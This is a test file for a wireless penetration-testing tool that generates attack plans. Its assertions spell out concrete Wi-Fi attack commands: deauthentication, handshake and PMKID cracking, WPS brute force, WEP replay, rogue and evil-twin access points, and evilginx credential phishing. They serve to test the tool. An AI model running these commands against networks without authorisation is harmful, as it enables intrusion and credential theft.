"""Tests for airwarden.guide — the per-target, terminal-by-terminal plan."""
from __future__ import annotations

import json
import re
from pathlib import Path

import pytest
from typer.testing import CliRunner

import airwarden.cli as cli
from airwarden.focus import (
    BR_ENTERPRISE,
    BR_OPEN,
    BR_OWE,
    BR_WEP,
    BR_WPA2,
    BR_WPA3,
    BR_WPA3_TRANSITION,
)
from airwarden.guide import (
    ALTERNATIVE,
    NOT_APPLICABLE,
    T1,
    T2,
    T3,
    T4,
    USED,
    build_guide,
    guide_to_text,
)
from airwarden.playbook import Target
from airwarden.techniques import TECHNIQUES

TERMINALS = {T1, T2, T3, T4}
_PLACEHOLDER = re.compile(
    r"\{(bssid|ssid|channel|iface|iface2|client|workdir|slug|wordlist|pcap)\}"
)

_BSSID = "F0:9F:C2:6A:88:26"
_CLIENT = "BA:49:A9:53:A1:8C"

_WPA2 = Target(
    bssid=_BSSID,
    ssid="Corp Net",
    channel=6,
    encryption="wpa2",
    clients=[_CLIENT],
)


def _commands(guide) -> str:
    parts: list[str] = []
    for phase in guide.phases:
        for step in phase.steps:
            parts.extend(step.commands)
    for alt in guide.alternatives:
        for step in alt.steps:
            parts.extend(step.commands)
    return "\n".join(parts)


def _status(guide, tid: str) -> str:
    row = next(c for c in guide.coverage if c.id == tid)
    return row.status


def test_coverage_names_every_technique_in_order() -> None:
    guide = build_guide(_WPA2, pcap="cap-01.cap")
    assert [c.id for c in guide.coverage] == [t.id for t in TECHNIQUES]
    assert {c.status for c in guide.coverage} <= {USED, ALTERNATIVE, NOT_APPLICABLE}


def test_every_step_runs_in_a_known_terminal_and_has_no_unfilled_placeholder() -> None:
    for target in (_WPA2, Target(_BSSID, "Legacy", 1, "wep"), Target(_BSSID, "Home", 36, "wpa3")):
        guide = build_guide(target, pcap="cap-01.cap")
        for phase in guide.phases:
            for step in phase.steps:
                assert step.terminal in TERMINALS, step
        for alt in guide.alternatives:
            for step in alt.steps:
                assert step.terminal in TERMINALS, step
        assert not _PLACEHOLDER.search(_commands(guide))


def test_guide_ids_are_unique() -> None:
    guide = build_guide(_WPA2, pcap="cap-01.cap")
    ids = [s.id for p in guide.phases for s in p.steps]
    assert len(ids) == len(set(ids))


def test_wpa2_plain_fills_bssid_channel_client_and_file_names() -> None:
    guide = build_guide(_WPA2, pcap="cap-01.cap", workdir="/tmp/caps")
    assert guide.branch == BR_WPA2
    text = _commands(guide)
    assert "sudo airodump-ng -c 6 --bssid f0:9f:c2:6a:88:26 -w /tmp/caps/Corp-Net wlan0mon" in text
    assert (
        "sudo aireplay-ng --deauth 10 -a f0:9f:c2:6a:88:26 -c ba:49:a9:53:a1:8c wlan0mon"
        in text
    )
    assert "hcxpcapngtool -o /tmp/caps/Corp-Net.hc22000 /tmp/caps/Corp-Net-01.cap" in text
    assert (
        "hashcat -m 22000 -a 0 /tmp/caps/Corp-Net.hc22000 /usr/share/wordlists/rockyou.txt"
        in text
    )
    assert (
        "aircrack-ng -w /usr/share/wordlists/rockyou.txt -b f0:9f:c2:6a:88:26"
        " /tmp/caps/Corp-Net-01.cap" in text
    )
    assert 'ssid="Corp Net"' in text
    assert 'psk="<PSK>"' in text
    assert _status(guide, "C1") == USED
    assert _status(guide, "C2") == USED
    assert _status(guide, "C10") == USED
    assert _status(guide, "B1") == NOT_APPLICABLE
    assert guide.warnings == []


def test_wpa2_with_handshake_skips_capture_and_uses_the_pcap() -> None:
    target = Target(_BSSID, "Corp Net", 6, "wpa2", handshake=True)
    guide = build_guide(target, pcap="/evidence/ch6.cap")
    main = "\n".join(c for p in guide.phases for s in p.steps for c in s.commands)
    assert "airodump-ng -c" not in main
    assert "aireplay-ng --deauth" not in main
    assert "hcxpcapngtool -o ~/wifi/Corp-Net.hc22000 /evidence/ch6.cap" in main
    # the main path starts at step 1.3 (verify), the capture steps are only fallbacks
    assert guide.phases[1].steps[0].id == "1.0"
    assert any(a.technique == "C1" for a in guide.alternatives)
    assert _status(guide, "C1") == ALTERNATIVE
    assert "handshake: already in the capture" in guide.facts


def test_wpa2_without_client_offers_pmkid_as_main_path() -> None:
    target = Target(_BSSID, "Corp Net", 6, "wpa2")
    guide = build_guide(target, workdir="~/wifi")
    text = _commands(guide)
    assert "sudo hcxdumptool -i wlan0mon -w ~/wifi/Corp-Net-pmkid.pcapng -c 6 --rds=2 -A" in text
    assert "aireplay-ng --deauth" not in text
    assert _status(guide, "C6") == USED
    assert _status(guide, "C2") == ALTERNATIVE


def test_wps_enabled_adds_pixie_dust_alternative_and_pin_brute() -> None:
    target = Target(_BSSID, "Corp Net", 6, "wpa2", clients=[_CLIENT], wps=True)
    guide = build_guide(target, pcap="cap-01.cap")
    alt = next(a for a in guide.alternatives if a.technique == "C8")
    alt_text = "\n".join(c for s in alt.steps for c in s.commands)
    assert "sudo wash -i wlan0mon -c 6" in alt_text
    assert "reaver" in alt_text and "-K 1" in alt_text
    assert "-S -N -L" in alt_text  # PIN brute (C9) when Pixie Dust fails
    assert _status(guide, "C8") == ALTERNATIVE
    assert _status(guide, "C9") == ALTERNATIVE
    assert any("WPS: enabled" in f for f in guide.facts)


def test_open_branch_connects_without_a_key_and_sniffs_the_portal() -> None:
    target = Target("AA:BB:CC:DD:EE:01", "Cafe-Free", 6, "open", clients=["11:22:33:44:55:66"])
    guide = build_guide(target)
    assert guide.branch == BR_OPEN
    text = _commands(guide)
    assert "key_mgmt=NONE" in text
    assert "curl -i -m 5 http://<GATEWAY>/" in text
    assert "admin:admin" in text
    assert _status(guide, "A1") == USED
    assert _status(guide, "A2") == USED
    assert _status(guide, "A4") == USED
    assert any(a.technique == "A3" for a in guide.alternatives)


def test_wep_branch_replays_arp_and_cracks_with_aircrack() -> None:
    target = Target("AA:BB:CC:DD:EE:02", "legacy", 1, "wep", clients=["11:22:33:44:55:66"])
    guide = build_guide(target)
    assert guide.branch == BR_WEP
    text = _commands(guide)
    assert "aireplay-ng --arpreplay -b aa:bb:cc:dd:ee:02" in text
    assert "aircrack-ng ~/wifi/legacy-01.cap" in text
    assert "wep_key0=" in text
    assert _status(guide, "B3") == USED
    assert _status(guide, "B4") == USED
    assert any(a.technique == "B2" for a in guide.alternatives)


def test_wpa3_only_warns_and_guesses_online() -> None:
    target = Target(_BSSID, "Home 5G", 36, "wpa3")
    guide = build_guide(target)
    assert guide.branch == BR_WPA3
    text = _commands(guide)
    assert "./wacker.py --wordlist /usr/share/wordlists/rockyou.txt --ssid Home 5G" in text
    assert "--freq 5180" in text
    assert any("no offline attack" in w for w in guide.warnings)
    assert _status(guide, "D4") == USED
    assert any(a.technique == "D5" for a in guide.alternatives)


def test_wpa3_transition_builds_a_psk_twin_and_cracks_it() -> None:
    target = Target(_BSSID, "Home 5G", 36, "wpa3", transition=True, clients=[_CLIENT])
    guide = build_guide(target)
    assert guide.branch == BR_WPA3_TRANSITION
    text = _commands(guide)
    assert "hostapd-mana" in text
    assert "wpa_key_mgmt=WPA-PSK" in text
    assert "hashcat -a 0 -m 22000" in text
    assert _status(guide, "D2") == USED
    assert _status(guide, "D1") == USED


def test_owe_branch_joins_without_a_key() -> None:
    target = Target("F0:9F:C2:71:AF:2F", "wifi-gratis", 44, "owe")
    guide = build_guide(target)
    assert guide.branch == BR_OWE
    assert "key_mgmt=OWE" in _commands(guide)
    assert _status(guide, "F1") == USED


def test_enterprise_peap_rogue_records_mschapv2_and_connects() -> None:
    target = Target("F0:9F:C2:71:22:17", "wifi-global", 44, "enterprise", clients=[_CLIENT])
    guide = build_guide(target, pcap="cap-01.cap", eap=["peap"])
    assert guide.branch == BR_ENTERPRISE
    text = _commands(guide)
    assert "--auth wpa-eap --essid \"wifi-global\" --creds --negotiate gtc-downgrade" in text
    assert "hashcat -m 5500" in text
    assert 'eap=PEAP' in text
    assert _status(guide, "E3") == USED
    assert _status(guide, "E4") == ALTERNATIVE
    assert _status(guide, "E14") == USED


def test_enterprise_md5_cracks_mode_4800() -> None:
    target = Target("F0:9F:C2:71:22:17", "wifi-global", 44, "enterprise", clients=[_CLIENT])
    guide = build_guide(target, pcap="cap-01.cap", eap=["md5"])
    text = _commands(guide)
    assert "hcxpcapngtool --eapmd5=" in text
    assert "hashcat -m 4800" in text
    assert "eapmd5pass" in text
    assert _status(guide, "E2") == USED
    assert _status(guide, "E14") == USED


def test_enterprise_tls_uses_sycophant_relay() -> None:
    target = Target("F0:9F:C2:71:22:17", "wifi-global", 44, "enterprise", clients=[_CLIENT])
    guide = build_guide(target, pcap="cap-01.cap", eap=["tls"])
    text = _commands(guide)
    assert "berate_ap --eap --mana-wpe --wpa-sycophant" in text
    assert _status(guide, "E6") == USED
    assert any(a.technique == "E5" for a in guide.alternatives)


def test_enterprise_sim_reads_the_imsi_and_does_not_claim_a_crack() -> None:
    target = Target("F0:9F:C2:71:22:17", "wifi-global", 44, "enterprise", clients=[_CLIENT])
    guide = build_guide(target, pcap="cap-01.cap", eap=["sim"])
    text = _commands(guide)
    assert "eap.identity" in text
    assert _status(guide, "E12") == USED
    main = "\n".join(c for p in guide.phases for st in p.steps for c in st.commands)
    assert "hashcat" not in main


def test_enterprise_phishing_paths_are_offered_for_a_probed_absent_ssid() -> None:
    target = Target("F0:9F:C2:71:22:17", "wifi-global", 44, "enterprise", clients=[_CLIENT])
    guide = build_guide(target, pcap="cap-01.cap", eap=["peap"], probed_ssid="OldCorp")
    techniques = {a.technique for a in guide.alternatives}
    assert {"E8", "E9", "E10", "E11"} <= techniques
    text = _commands(guide)
    assert '--essid "OldCorp" --interface wlan1 --hostile-portal' in text
    assert '--essid "OldCorp" --interface wlan1 --captive-portal' in text
    assert "hashcat -a 0 -m 5600" in text
    assert "wget -r -k -l 10 -p" in text
    assert "evilginx" in text
    assert _status(guide, "E8") == ALTERNATIVE
    assert _status(guide, "E9") == ALTERNATIVE


def test_hidden_ssid_warns_and_offers_mdk4_probe_bruteforce() -> None:
    target = Target(_BSSID, "", 6, "wpa2", hidden=True)
    guide = build_guide(target, pcap="cap-01.cap")
    assert any("hidden" in w.lower() for w in guide.warnings)
    assert f"sudo mdk4 wlan0mon p -t {_BSSID.lower()} -f ~/wifi/ssids.txt" in _commands(guide)
    assert _status(guide, "A0") == USED


@pytest.mark.parametrize(
    "target,expected",
    [
        (_WPA2, BR_WPA2),
        (Target(_BSSID, "Legacy", 1, "wep"), BR_WEP),
        (Target(_BSSID, "Home", 36, "wpa3"), BR_WPA3),
        (Target(_BSSID, "Home", 36, "wpa3", transition=True), BR_WPA3_TRANSITION),
        (Target(_BSSID, "wifi-global", 44, "enterprise"), BR_ENTERPRISE),
        (Target(_BSSID, "wifi-gratis", 44, "owe"), BR_OWE),
        (Target("AA:BB:CC:DD:EE:01", "Cafe-Free", 6, "open"), BR_OPEN),
    ],
)
def test_every_branch_renders_text_and_json(target: Target, expected: str) -> None:
    guide = build_guide(target, pcap="cap-01.cap")
    assert guide.branch == expected
    data = guide.to_dict()
    assert json.loads(json.dumps(data))["branch"] == expected
    text = guide_to_text(guide)
    assert "COVERAGE" in text
    assert target.bssid.lower() in text
    assert sum(len(p.steps) for p in guide.phases) > 0


# -- CLI --------------------------------------------------------------------

runner = CliRunner()
ENV = {"COLUMNS": "160", "AIRWARDEN_REDACT_MACS": None, "AIRWARDEN_AUTHORIZED": None}

_CSV = (
    "BSSID, First time seen, Last time seen, channel, Speed, Privacy, Cipher, "
    "Authentication, Power, # beacons, # IV, LAN IP, ID-length, ESSID, Key\n"
    "F0:9F:C2:6A:88:26, t, t, 6, 54, WPA2, CCMP, PSK, -40, 120, 0, 0.0.0.0, 8, Corp Net,\n"
    "\n"
    "Station MAC, First time seen, Last time seen, Power, # packets, BSSID, Probed ESSIDs\n"
    "BA:49:A9:53:A1:8C, t, t, -50, 12, F0:9F:C2:6A:88:26,\n"
)


def test_cli_focus_json(tmp_path: Path) -> None:
    csv_path = tmp_path / "scan-01.csv"
    csv_path.write_text(_CSV, encoding="utf-8")
    result = runner.invoke(cli.app, ["focus", str(csv_path), "--json"], env=ENV)
    assert result.exit_code == 0, result.output
    data = json.loads(result.output)
    assert data["channels"][0]["channel"] == 6
    assert data["channels"][0]["capture_command"].endswith("-c 6 -w ~/wifi/scan-01-c6 wlan0mon")


def test_cli_focus_missing_file(tmp_path: Path) -> None:
    result = runner.invoke(cli.app, ["focus", str(tmp_path / "nope.csv")], env=ENV)
    assert result.exit_code == cli.EXIT_CAPTURE


def test_cli_guide_writes_text_and_json(tmp_path: Path) -> None:
    csv_path = tmp_path / "scan-01.csv"
    csv_path.write_text(_CSV, encoding="utf-8")
    out = tmp_path / "guide.txt"

    result = runner.invoke(
        cli.app,
        ["guide", str(csv_path), "--bssid", "f0:9f:c2:6a:88:26", "-o", str(out)],
        env=ENV,
    )
    assert result.exit_code == 0, result.output
    assert "Corp Net" in result.output
    assert "PHASE" in result.output
    assert "COVERAGE" in result.output or "TECHNIQUE COVERAGE" in result.output
    body = out.read_text(encoding="utf-8")
    assert "sudo airodump-ng -c 6 --bssid f0:9f:c2:6a:88:26" in body
    assert "COVERAGE" in body

    result = runner.invoke(
        cli.app,
        ["guide", str(csv_path), "--bssid", "f0:9f:c2:6a:88:26", "--json"],
        env=ENV,
    )
    assert result.exit_code == 0, result.output
    data = json.loads(result.output[result.output.index("{"):])
    assert data["bssid"] == "f0:9f:c2:6a:88:26"
    assert data["branch"] == "WPA2-PSK"


def test_cli_guide_unknown_target_lists_candidates(tmp_path: Path) -> None:
    csv_path = tmp_path / "scan-01.csv"
    csv_path.write_text(_CSV, encoding="utf-8")
    result = runner.invoke(
        cli.app, ["guide", str(csv_path), "--bssid", "00:11:22:33:44:55"], env=ENV
    )
    assert result.exit_code == cli.EXIT_CAPTURE
    assert "Corp Net" in result.output


def test_cli_focus_garbage_csv_exits_cleanly(tmp_path: Path) -> None:
    bad = tmp_path / "bad.csv"
    bad.write_text("Network,NetType,ESSID\nx,Infra,y\n", encoding="utf-8")
    result = runner.invoke(cli.app, ["focus", str(bad)], env=ENV)
    assert result.exit_code == cli.EXIT_CAPTURE
    assert "Cannot read the scan CSV" in result.output
    assert "Traceback" not in result.output
